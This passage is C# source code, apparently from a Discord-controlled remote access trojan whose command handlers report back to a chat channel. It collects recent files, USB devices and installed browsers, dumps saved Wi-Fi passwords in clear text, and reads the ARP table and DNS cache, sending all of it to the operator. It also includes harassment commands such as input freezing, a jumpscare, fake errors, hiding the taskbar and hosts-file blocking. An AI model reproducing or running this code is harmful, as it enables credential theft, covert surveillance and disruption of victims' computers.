                    lines.Add(file.LastWriteTime.ToString("yyyy-MM-dd HH:mm") + "  " +
                              Path.GetFileNameWithoutExtension(file.Name));
                }
            }
            catch (Exception)
            {
                // a profile with no Recent folder has nothing to report
            }
            try
            {
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(
                    @"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs"))
                {
                    if (key != null)
                    {
                        foreach (string name in key.GetValueNames().Where(n => n != "MRUListEx").Take(20))
                        {
                            lines.Add("recentdocs: " + name);
                        }
                    }
                }
            }
            catch (Exception)
            {
                // same
            }
            if (lines.Count == 0)
            {
                await Send_message(channelid, "recentfiles: nothing found");
                return;
            }
            await SendText(channelid, string.Join(Environment.NewLine, lines), "recent.txt");
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Lists USB-attached PnP devices through WMI, capped at 60 entries.</summary>
        public static async Task UsbDevices(string channelid)
        {
            List<string> lines = new List<string>();
            try
            {
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher(
                    "SELECT DeviceID, Description FROM Win32_PnPEntity WHERE PNPDeviceID LIKE 'USB%'"))
                {
                    foreach (ManagementObject device in searcher.Get())
                    {
                        using (device)
                        {
                            lines.Add(Convert.ToString(device["Description"]) + " | " +
                                      Convert.ToString(device["DeviceID"]));
                            if (lines.Count >= 60) break;
                        }
                    }
                }
            }
            catch (Exception error)
            {
                await Send_message(channelid, "usb failed: `" + error.Message + "`");
                return;
            }
            if (lines.Count == 0)
            {
                await Send_message(channelid, "usb: none found");
                return;
            }
            await SendText(channelid, string.Join(Environment.NewLine, lines), "usb.txt");
            await Send_message(channelid, "Command executed! (" + lines.Count + " devices)");
        }

        /// <summary>Checks App Paths and the usual Program Files locations for installed browsers.</summary>
        public static async Task InstalledBrowsers(string channelid)
        {
            string[] executables = { "chrome.exe", "msedge.exe", "firefox.exe", "brave.exe", "opera.exe", "vivaldi.exe" };
            List<string> found = new List<string>();
            foreach (string executable in executables)
            {
                string path = FindAppPath(executable);
                if (path != null && !found.Contains(path))
                {
                    found.Add(path);
                }
            }
            if (found.Count == 0)
            {
                await Send_message(channelid, "browsers: none found");
                return;
            }
            await SendText(channelid, string.Join(Environment.NewLine, found), "browsers.txt");
            await Send_message(channelid, "Command executed! (" + found.Count + " browsers)");
        }

        /// <summary>Resolves an executable through App Paths in both registry views and HKCU.</summary>
        private static string FindAppPath(string executable)
        {
            string relative = @"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\" + executable;
            foreach (RegistryHive hive in new[] { RegistryHive.CurrentUser, RegistryHive.LocalMachine })
            {
                foreach (RegistryView view in new[] { RegistryView.Registry64, RegistryView.Registry32 })
                {
                    try
                    {
                        using (RegistryKey baseKey = RegistryKey.OpenBaseKey(hive, view))
                        using (RegistryKey key = baseKey.OpenSubKey(relative))
                        {
                            if (key == null) continue;
                            string value = Convert.ToString(key.GetValue(null)).Trim().Trim('"');
                            if (value.Length > 0 && File.Exists(value)) return value;
                        }
                    }
                    catch (Exception)
                    {
                        // a view that does not exist on this build is skipped
                    }
                }
            }
            return null;
        }

        // ---------------------------------------------------------------------------------
        // Interaction & trolling
        // ---------------------------------------------------------------------------------

        /// <summary>Shows a modal error box with the supplied text on its own STA thread.</summary>
        public static async Task FakeError(string channelid, string argument)
        {
            string text = string.IsNullOrEmpty(argument) ? "An unexpected error has occurred." : argument;
            RunSta(delegate
            {
                MessageBox.Show(text, "Error", MessageBoxButtons.OK, MessageBoxIcon.Error);
                return true;
            });
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Shows up to 20 information boxes with the supplied text.</summary>
        public static async Task PopupMessage(string channelid, string argument)
        {
            string text = (argument ?? string.Empty).Trim();
            int count = 1;
            int space = text.IndexOf(' ');
            if (space > 0)
            {
                int parsed;
                if (int.TryParse(text.Substring(0, space), out parsed))
                {
                    count = Math.Max(1, Math.Min(20, parsed));
                    text = text.Substring(space + 1).Trim();
                }
            }
            if (text.Length == 0) text = "Hello";
            string body = text;
            int total = count;
            Thread thread = new Thread(delegate()
            {
                for (int index = 0; index < total; index++)
                {
                    MessageBox.Show(body, "Message", MessageBoxButtons.OK, MessageBoxIcon.Information);
                }
            });
            thread.IsBackground = true;
            thread.SetApartmentState(ApartmentState.STA);
            thread.Start();
            await Send_message(channelid, "Command executed! (" + count + " popups)");
        }

        /// <summary>Raises or lowers the system volume five steps using the media keys.</summary>
        public static async Task VolumeStep(string channelid, bool up)
        {
            byte key = up ? (byte)0xAF : (byte)0xAE;
            for (int index = 0; index < 5; index++)
            {
                keybd_event(key, 0, 0, UIntPtr.Zero);
                keybd_event(key, 0, 2, UIntPtr.Zero);
                Thread.Sleep(20);
            }
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Toggles the system mute state.</summary>
        public static async Task ToggleMute(string channelid)
        {
            keybd_event(0xAD, 0, 0, UIntPtr.Zero);
            keybd_event(0xAD, 0, 2, UIntPtr.Zero);
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Powers the monitors off through the broadcast system command.</summary>
        public static async Task MonitorsOff(string channelid)
        {
            IntPtr result;
            SendMessageTimeout(new IntPtr(0xFFFF), 0x0112, new IntPtr(0xF170), new IntPtr(2), 2, 1000, out result);
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Downloads an image and opens it in the default viewer.</summary>
        public static async Task ShowImage(string channelid, string argument)
        {
            string url = (argument ?? string.Empty).Trim();
            if (url.Length == 0)
            {
                await Send_message(channelid, "usage: `!showimage <url>`");
                return;
            }
            try
            {
                byte[] data = await LinkToBytes(url);
                if (data == null || data.Length == 0 || data.Length > 20 * 1024 * 1024)
                {
                    await Send_message(channelid, "showimage: empty or oversized image");
                    return;
                }
                string path = Path.Combine(Path.GetTempPath(), "img-" + Guid.NewGuid().ToString("N") + ".jpg");
                File.WriteAllBytes(path, data);
                Process.Start(new ProcessStartInfo(path) { UseShellExecute = true });
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "showimage failed: `" + error.Message + "`");
            }
        }

        /// <summary>
        /// Full-screen flash with a sound. With no URL the frame is drawn red with large text, so
        /// the command works offline. The window closes itself after three seconds.
        /// </summary>
        public static async Task Jumpscare(string channelid, string argument)
        {
            string url = (argument ?? string.Empty).Trim();
            Image picture = null;
            if (url.Length > 0)
            {
                try
                {
                    byte[] data = await LinkToBytes(url);
                    if (data != null && data.Length > 0 && data.Length <= 20 * 1024 * 1024)
                    {
                        picture = Image.FromStream(new MemoryStream(data));
                    }
                }
                catch (Exception)
                {
                    // a dead link still gets the drawn frame below
                }
            }
            Image frame = picture;
            Thread thread = new Thread(delegate()
            {
                try
                {
                    Form form = new Form();
                    form.FormBorderStyle = FormBorderStyle.None;
                    form.WindowState = FormWindowState.Maximized;
                    form.TopMost = true;
                    form.BackColor = Color.Black;
                    if (frame != null)
                    {
                        PictureBox box = new PictureBox();
                        box.Dock = DockStyle.Fill;
                        box.SizeMode = PictureBoxSizeMode.Zoom;
                        box.Image = frame;
                        form.Controls.Add(box);
                    }
                    else
                    {
                        Label label = new Label();
                        label.Dock = DockStyle.Fill;
                        label.TextAlign = ContentAlignment.MiddleCenter;
                        label.Font = new Font("Segoe UI", 96F, FontStyle.Bold);
                        label.ForeColor = Color.White;
                        label.BackColor = Color.DarkRed;
                        label.Text = "BOO";
                        form.Controls.Add(label);
                    }
                    System.Media.SystemSounds.Hand.Play();
                    System.Windows.Forms.Timer timer = new System.Windows.Forms.Timer();
                    timer.Interval = 3000;
                    timer.Tick += delegate
                    {
                        timer.Stop();
                        form.Close();
                    };
                    timer.Start();
                    Application.Run(form);
                }
                catch (Exception)
                {
                    // a session with no interactive desktop has nothing to draw on
                }
            });
            thread.IsBackground = true;
            thread.SetApartmentState(ApartmentState.STA);
            thread.Start();
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Opens the video in the default browser.</summary>
        public static async Task Rickroll(string channelid)
        {
            try
            {
                Process.Start(new ProcessStartInfo("https://www.youtube.com/watch?v=dQw4w9WgXcQ")
                {
                    UseShellExecute = true
                });
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "rickroll failed: `" + error.Message + "`");
            }
        }

        /// <summary>Minimises every window with the Win+D shortcut.</summary>
        public static async Task MinimiseAll(string channelid)
        {
            keybd_event(0x5B, 0, 0, UIntPtr.Zero);
            keybd_event(0x44, 0, 0, UIntPtr.Zero);
            keybd_event(0x44, 0, 2, UIntPtr.Zero);
            keybd_event(0x5B, 0, 2, UIntPtr.Zero);
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Draws the supplied text over the desktop for ten seconds.</summary>
        public static async Task DesktopText(string channelid, string argument)
        {
            string text = string.IsNullOrEmpty(argument) ? "Hello" : argument;
            Thread thread = new Thread(delegate()
            {
                try
                {
                    Form form = new Form();
                    form.FormBorderStyle = FormBorderStyle.None;
                    form.WindowState = FormWindowState.Maximized;
                    form.TopMost = true;
                    form.BackColor = Color.Black;
                    form.Opacity = 0.55;
                    Label label = new Label();
                    label.Dock = DockStyle.Fill;
                    label.TextAlign = ContentAlignment.MiddleCenter;
                    label.Font = new Font("Segoe UI", 48F, FontStyle.Bold);
                    label.ForeColor = Color.White;
                    label.Text = text;
                    form.Controls.Add(label);
                    System.Windows.Forms.Timer timer = new System.Windows.Forms.Timer();
                    timer.Interval = 10000;
                    timer.Tick += delegate
                    {
                        timer.Stop();
                        form.Close();
                    };
                    timer.Start();
                    Application.Run(form);
                }
                catch (Exception)
                {
                    // no desktop, no text
                }
            });
            thread.IsBackground = true;
            thread.SetApartmentState(ApartmentState.STA);
            thread.Start();
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Shakes the cursor in a small square for about half a second.</summary>
        public static async Task ShakeCursor(string channelid)
        {
            POINT point;
            if (!GetCursorPos(out point))
            {
                await Send_message(channelid, "shake: cursor position unavailable");
                return;
            }
            for (int index = 0; index < 40; index++)
            {
                int dx = (index % 2 == 0) ? 18 : -18;
                int dy = (index % 4 < 2) ? 12 : -12;
                SetCursorPos(point.X + dx, point.Y + dy);
                Thread.Sleep(12);
            }
            SetCursorPos(point.X, point.Y);
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Presses 60 random alphanumeric keys over three seconds.</summary>
        public static async Task SpamKeys(string channelid)
        {
            const string alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
            for (int index = 0; index < 60; index++)
            {
                byte key = (byte)alphabet[Rng.Next(alphabet.Length)];
                keybd_event(key, 0, 0, UIntPtr.Zero);
                keybd_event(key, 0, 2, UIntPtr.Zero);
                Thread.Sleep(50);
            }
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Covers the primary screen with black for five seconds.</summary>
        public static async Task BlackScreen(string channelid)
        {
            Thread thread = new Thread(delegate()
            {
                try
                {
                    Form form = new Form();
                    form.FormBorderStyle = FormBorderStyle.None;
                    form.WindowState = FormWindowState.Maximized;
                    form.TopMost = true;
                    form.BackColor = Color.Black;
                    System.Windows.Forms.Timer timer = new System.Windows.Forms.Timer();
                    timer.Interval = 5000;
                    timer.Tick += delegate
                    {
                        timer.Stop();
                        form.Close();
                    };
                    timer.Start();
                    Application.Run(form);
                }
                catch (Exception)
                {
                    // no interactive desktop
                }
            });
            thread.IsBackground = true;
            thread.SetApartmentState(ApartmentState.STA);
            thread.Start();
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Shows up to 20 information boxes carrying the supplied text.</summary>
        public static async Task MessageSpam(string channelid, string argument)
        {
            string text = (argument ?? string.Empty).Trim();
            int count = 1;
            int space = text.IndexOf(' ');
            if (space > 0)
            {
                int parsed;
                if (int.TryParse(text.Substring(0, space), out parsed))
                {
                    count = Math.Max(1, Math.Min(20, parsed));
                    text = text.Substring(space + 1).Trim();
                }
            }
            if (text.Length == 0) text = "Hello";
            string body = text;
            int total = count;
            Thread thread = new Thread(delegate()
            {
                for (int index = 0; index < total; index++)
                {
                    MessageBox.Show(body, "Notice", MessageBoxButtons.OK, MessageBoxIcon.Warning);
                }
            });
            thread.IsBackground = true;
            thread.SetApartmentState(ApartmentState.STA);
            thread.Start();
            await Send_message(channelid, "Command executed! (" + count + " messages)");
        }

        /// <summary>
        /// Adds the domain to the hosts file, pointing both address families at loopback.
        /// A duplicate line is not written twice.
        /// </summary>
        public static async Task BlockSite(string channelid, string argument)
        {
            string domain = (argument ?? string.Empty).Trim().ToLowerInvariant();
            if (!IsValidDomain(domain))
            {
                await Send_message(channelid, "usage: `!blocksite <domain>`");
                return;
            }
            try
            {
                string hosts = HostsPath();
                string[] lines = File.ReadAllLines(hosts);
                if (lines.Any(line => line.TrimEnd().EndsWith(" " + domain, StringComparison.OrdinalIgnoreCase)))
                {
                    await Send_message(channelid, "blocksite: already blocked");
                    return;
                }
                File.AppendAllText(hosts,
                    Environment.NewLine + "127.0.0.1 " + domain + Environment.NewLine +
                    "::1 " + domain + Environment.NewLine);
                await RunCapture("ipconfig.exe", "/flushdns", 10000);
                await Send_message(channelid, "blocked " + domain);
            }
            catch (Exception error)
            {
                await Send_message(channelid, "blocksite failed: `" + error.Message + "` (admin required)");
            }
        }

        /// <summary>Removes every hosts line that names the domain.</summary>
        public static async Task UnblockSite(string channelid, string argument)
        {
            string domain = (argument ?? string.Empty).Trim().ToLowerInvariant();
            if (!IsValidDomain(domain))
            {
                await Send_message(channelid, "usage: `!unblocksite <domain>`");
                return;
            }
            try
            {
                string hosts = HostsPath();
                string[] lines = File.ReadAllLines(hosts);
                List<string> kept = lines.Where(line =>
                    !line.TrimEnd().EndsWith(" " + domain, StringComparison.OrdinalIgnoreCase)).ToList();
                if (kept.Count == lines.Length)
                {
                    await Send_message(channelid, "unblocksite: not present");
                    return;
                }
                File.WriteAllLines(hosts, kept);
                await RunCapture("ipconfig.exe", "/flushdns", 10000);
                await Send_message(channelid, "unblocked " + domain);
            }
            catch (Exception error)
            {
                await Send_message(channelid, "unblocksite failed: `" + error.Message + "` (admin required)");
            }
        }

        /// <summary>Rejects anything that is not a plain dotted name, so the hosts file stays sane.</summary>
        private static bool IsValidDomain(string domain)
        {
            if (string.IsNullOrEmpty(domain) || domain.Length > 253) return false;
            if (domain.Contains(" ") || domain.Contains("/") || domain.Contains("\\")) return false;
            return domain.Contains(".");
        }

        /// <summary>Full path of the Windows hosts file.</summary>
        private static string HostsPath()
        {
            return Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System),
                @"drivers\etc\hosts");
        }

        /// <summary>Hides or shows the taskbar window.</summary>
        public static async Task TaskbarVisibility(string channelid, bool visible)
        {
            IntPtr taskbar = FindWindow("Shell_TrayWnd", null);
            if (taskbar == IntPtr.Zero)
            {
                await Send_message(channelid, "taskbar window not found");
                return;
            }
            ShowWindow(taskbar, visible ? 5 : 0);
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>
        /// Hides or shows desktop icons by toggling the shell view window. Win10 hosts the view
        /// under Progman on some builds and under a WorkerW sibling on others, so both are tried.
        /// </summary>
        public static async Task DesktopVisibility(string channelid, bool visible)
        {
            IntPtr view = FindWindowEx(FindWindow("Progman", null), IntPtr.Zero, "SHELLDLL_DefView", null);
            if (view == IntPtr.Zero)
            {
                EnumWindows(delegate(IntPtr window, IntPtr parameter)
                {
                    IntPtr candidate = FindWindowEx(window, IntPtr.Zero, "SHELLDLL_DefView", null);
                    if (candidate != IntPtr.Zero)
                    {
                        view = candidate;
                        return false;
                    }
                    return true;
                }, IntPtr.Zero);
            }
            if (view == IntPtr.Zero)
            {
                await Send_message(channelid, "desktop view not found");
                return;
            }
            ShowWindow(view, visible ? 5 : 0);
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Swaps or restores the primary mouse buttons.</summary>
        public static async Task SwapMouse(string channelid, bool swapped)
        {
            SwapMouseButton(swapped);
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Opens or closes the first CD-ROM tray through MCI.</summary>
        public static async Task CdromTray(string channelid, string argument)
        {
            string action = (argument ?? "open").Trim().ToLowerInvariant();
            string command = "set cdaudio door " + (action == "close" ? "closed" : "open");
            int result = mciSendString(command, null, 0, IntPtr.Zero);
            if (result != 0)
            {
                // the alias has to exist before "set" works on some drivers
                mciSendString("open cdaudio", null, 0, IntPtr.Zero);
                result = mciSendString(command, null, 0, IntPtr.Zero);
            }
            await Send_message(channelid, result == 0
                ? "Command executed!"
                : "cdrom failed: mci " + result);
        }

        /// <summary>Plays a short three-tone beep through the system speaker API.</summary>
        public static async Task BeepPattern(string channelid)
        {
            try
            {
                Console.Beep(880, 200);
                Console.Beep(660, 200);
                Console.Beep(990, 300);
                await Send_message(channelid, "Command executed!");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "beep failed: `" + error.Message + "`");
            }
        }

        /// <summary>
        /// Hides or shows the cursor. ShowCursor keeps a per-thread display counter, so the call
        /// is repeated until the count crosses zero in the requested direction.
        /// </summary>
        public static async Task CursorVisibility(string channelid, string argument)
        {
            string action = (argument ?? string.Empty).Trim().ToLowerInvariant();
            if (action != "hide" && action != "show")
            {
                await Send_message(channelid, "usage: `!cursor hide|show`");
                return;
            }
            bool hide = action == "hide";
            for (int index = 0; index < 12; index++)
            {
                int count = ShowCursor(hide ? false : true);
                if (hide && count < 0) break;
                if (!hide && count >= 0) break;
            }
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>Blocks keyboard and mouse input for the requested window, then releases it.</summary>
        public static async Task FreezeInput(string channelid, string argument)
        {
            int seconds;
            if (!int.TryParse((argument ?? string.Empty).Trim(), out seconds) || seconds < 1)
            {
                await Send_message(channelid, "usage: `!freeze <seconds>` (1-120)");
                return;
            }
            seconds = Math.Min(120, seconds);
            if (!IsAdmin())
            {
                await Send_message(channelid, "You dont have admin!");
                return;
            }
            if (!BlockInput(true))
            {
                await Send_message(channelid, "freeze failed: BlockInput refused");
                return;
            }
            await Send_message(channelid, "input frozen for " + seconds + "s");
            await Task.Delay(seconds * 1000);
            BlockInput(false);
            await Send_message(channelid, "input released");
        }

        /// <summary>
        /// Inverts the screen colours through the Magnification API. Calling it again restores
        /// the identity transform; the state flag keeps the two calls paired.
        /// </summary>
        public static async Task InvertScreen(string channelid)
        {
            try
            {
                if (!inverted)
                {
                    if (!MagInitialize())
                    {
                        await Send_message(channelid, "invert failed: magnification unavailable");
                        return;
                    }
                    MAGCOLOREFFECT effect = InversionEffect();
                    if (!MagSetFullscreenColorEffect(ref effect))
                    {
                        MagUninitialize();
                        await Send_message(channelid, "invert failed: effect rejected");
                        return;
                    }
                    inverted = true;
                    await Send_message(channelid, "screen inverted; run !invert again to restore");
                }
                else
                {
                    MAGCOLOREFFECT identity = IdentityEffect();
                    MagSetFullscreenColorEffect(ref identity);
                    MagUninitialize();
                    inverted = false;
                    await Send_message(channelid, "screen colours restored");
                }
            }
            catch (Exception error)
            {
                await Send_message(channelid, "invert failed: `" + error.Message + "`");
            }
        }

        /// <summary>Identity colour matrix for the Magnification API.</summary>
        private static MAGCOLOREFFECT IdentityEffect()
        {
            MAGCOLOREFFECT effect = new MAGCOLOREFFECT();
            effect.transform = new float[25];
            effect.transform[0] = 1f;
            effect.transform[6] = 1f;
            effect.transform[12] = 1f;
            effect.transform[18] = 1f;
            effect.transform[24] = 1f;
            return effect;
        }

        /// <summary>Negative colour matrix; the last row carries the +1 offset per channel.</summary>
        private static MAGCOLOREFFECT InversionEffect()
        {
            MAGCOLOREFFECT effect = new MAGCOLOREFFECT();
            effect.transform = new float[25];
            effect.transform[0] = -1f;
            effect.transform[6] = -1f;
            effect.transform[12] = -1f;
            effect.transform[18] = 1f;
            effect.transform[20] = 1f;
            effect.transform[21] = 1f;
            effect.transform[22] = 1f;
            effect.transform[24] = 1f;
            return effect;
        }

        // ---------------------------------------------------------------------------------
        // Network
        // ---------------------------------------------------------------------------------

        /// <summary>Lists visible wireless networks and their BSSIDs.</summary>
        public static async Task WifiList(string channelid)
        {
            string output = await RunCapture("netsh.exe", "wlan show networks mode=bssid", 30000);
            if (output.Trim().Length == 0)
            {
                await Send_message(channelid, "wifilist: no wireless service");
                return;
            }
            await SendText(channelid, output, "wifilist.txt");
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>
        /// Dumps saved wireless profiles with their clear-text keys. Profile names come from the
        /// same netsh output, so no locale-specific parsing beyond the "All User Profile" marker.
        /// </summary>
        public static async Task WifiPasswords(string channelid)
        {
            string profiles = await RunCapture("netsh.exe", "wlan show profiles", 30000);
            List<string> names = new List<string>();
            foreach (string line in profiles.Split('\n'))
            {
                int marker = line.IndexOf("All User Profile", StringComparison.OrdinalIgnoreCase);
                if (marker < 0) continue;
                int colon = line.IndexOf(':', marker);
                if (colon < 0) continue;
                string name = line.Substring(colon + 1).Trim();
                if (name.Length > 0) names.Add(name);
            }
            if (names.Count == 0)
            {
                await Send_message(channelid, "wifipasswords: no saved profiles");
                return;
            }
            StringBuilder report = new StringBuilder();
            foreach (string name in names.Take(20))
            {
                string details = await RunCapture("netsh.exe",
                    "wlan show profile name=\"" + name + "\" key=clear", 20000);
                string key = "unavailable";
                foreach (string line in details.Split('\n'))
                {
                    if (line.IndexOf("Key Content", StringComparison.OrdinalIgnoreCase) < 0) continue;
                    int colon = line.IndexOf(':');
                    if (colon >= 0) key = line.Substring(colon + 1).Trim();
                }
                report.AppendLine(name + " : " + key);
            }
            await SendText(channelid, report.ToString(), "wifipasswords.txt");
            await Send_message(channelid, "Command executed! (" + Math.Min(20, names.Count) + " profiles)");
        }

        /// <summary>Dumps the ARP table.</summary>
        public static async Task ArpTable(string channelid)
        {
            string output = await RunCapture("arp.exe", "-a", 15000);
            await SendText(channelid, output, "arp.txt");
            await Send_message(channelid, "Command executed!");
        }

        /// <summary>
        /// Shows the DNS resolver cache, or flushes it when the argument is "flush". Both go
        /// through ipconfig so the output matches what an operator sees in a console.
        /// </summary>
        public static async Task DnsCache(string channelid, string argument)
        {
            string action = (argument ?? string.Empty).Trim().ToLowerInvariant();
            if (action == "flush")
            {
                string flushed = await RunCapture("ipconfig.exe", "/flushdns", 15000);
                await SendText(channelid, flushed, "dnsflush.txt");
                await Send_message(channelid, "Command executed!");
                return;
            }
            string cache = await RunCapture("ipconfig.exe", "/displaydns", 20000);
            await SendText(channelid, cache, "dnscache.txt");
            await Send_message(channelid, "Command executed!");
        }

        // ---------------------------------------------------------------------------------
        // Native helpers
        // ---------------------------------------------------------------------------------

        /// <summary>Runs a function on a short-lived STA thread; required for Clipboard and WinForms.</summary>
        private static T RunSta<T>(Func<T> action)
        {
            T result = default(T);
            Thread thread = new Thread(delegate()
            {
                result = action();
            });
            thread.IsBackground = true;
            thread.SetApartmentState(ApartmentState.STA);
            thread.Start();
            thread.Join(5000);
            return result;
        }

        /// <summary>True while !invert has the negative colour matrix applied.</summary>
        private static bool inverted;

        [StructLayout(LayoutKind.Sequential)]
        private struct POINT
        {
            public int X;
            public int Y;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct WAVEFORMATEX
        {
            public ushort wFormatTag;
            public ushort nChannels;
            public uint nSamplesPerSec;
            public uint nAvgBytesPerSec;
            public ushort nBlockAlign;
            public ushort wBitsPerSample;
            public ushort cbSize;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct WAVEHDR
        {
            public IntPtr lpData;
            public uint dwBufferLength;
            public uint dwBytesRecorded;
            public IntPtr dwUser;
            public uint dwFlags;
            public uint dwLoops;
            public IntPtr lpNext;
            public IntPtr reserved;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct MAGCOLOREFFECT
        {
            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 25)]
            public float[] transform;
        }

        private delegate bool EnumWindowsProc(IntPtr window, IntPtr parameter);

        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool OpenProcessToken(IntPtr process, uint access, out IntPtr token);

        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool GetTokenInformation(IntPtr token, int infoClass, IntPtr info,
            int length, out int returned);

        [DllImport("advapi32.dll")]
        private static extern int GetSidSubAuthorityCount(IntPtr sid);

        [DllImport("advapi32.dll")]
        private static extern IntPtr GetSidSubAuthority(IntPtr sid, uint index);

        [DllImport("kernel32.dll")]
        private static extern bool CloseHandle(IntPtr handle);

        [DllImport("powrprof.dll", SetLastError = true)]
        private static extern bool SetSuspendState(bool hibernate, bool forceCritical, bool disableWakeEvent);

        [DllImport("user32.dll")]
        private static extern void keybd_event(byte virtualKey, byte scanCode, uint flags, UIntPtr extraInfo);

        [DllImport("user32.dll")]
        private static extern IntPtr SendMessageTimeout(IntPtr window, uint message, IntPtr wParam,
            IntPtr lParam, uint flags, uint timeout, out IntPtr result);

        [DllImport("user32.dll")]
        private static extern bool GetCursorPos(out POINT point);

        [DllImport("user32.dll")]
        private static extern bool SetCursorPos(int x, int y);

        [DllImport("user32.dll")]
        private static extern bool SwapMouseButton(bool swap);

        [DllImport("user32.dll")]
        private static extern int ShowCursor(bool show);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern IntPtr FindWindow(string className, string windowName);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern IntPtr FindWindowEx(IntPtr parent, IntPtr after, string className, string windowName);

        [DllImport("user32.dll")]
        private static extern bool ShowWindow(IntPtr window, int command);

        [DllImport("user32.dll")]
        private static extern bool EnumWindows(EnumWindowsProc callback, IntPtr parameter);

        [DllImport("winmm.dll", CharSet = CharSet.Unicode)]
        private static extern int mciSendString(string command, StringBuilder returnValue,
            int returnLength, IntPtr callback);

        [DllImport("winmm.dll")]
        private static extern int waveInOpen(out IntPtr device, uint deviceId, ref WAVEFORMATEX format,
            IntPtr callback, IntPtr instance, uint flags);

        [DllImport("winmm.dll")]
        private static extern int waveInPrepareHeader(IntPtr device, ref WAVEHDR header, uint size);

        [DllImport("winmm.dll")]
        private static extern int waveInUnprepareHeader(IntPtr device, ref WAVEHDR header, uint size);

        [DllImport("winmm.dll")]
        private static extern int waveInAddBuffer(IntPtr device, ref WAVEHDR header, uint size);

        [DllImport("winmm.dll")]
        private static extern int waveInStart(IntPtr device);

        [DllImport("winmm.dll")]
        private static extern int waveInStop(IntPtr device);

        [DllImport("winmm.dll")]
        private static extern int waveInReset(IntPtr device);

        [DllImport("winmm.dll")]
        private static extern int waveInClose(IntPtr device);

        [DllImport("magnification.dll")]
        private static extern bool MagInitialize();

        [DllImport("magnification.dll")]
        private static extern bool MagUninitialize();

        [DllImport("magnification.dll")]
        private static extern bool MagSetFullscreenColorEffect(ref MAGCOLOREFFECT effect);
    }
}
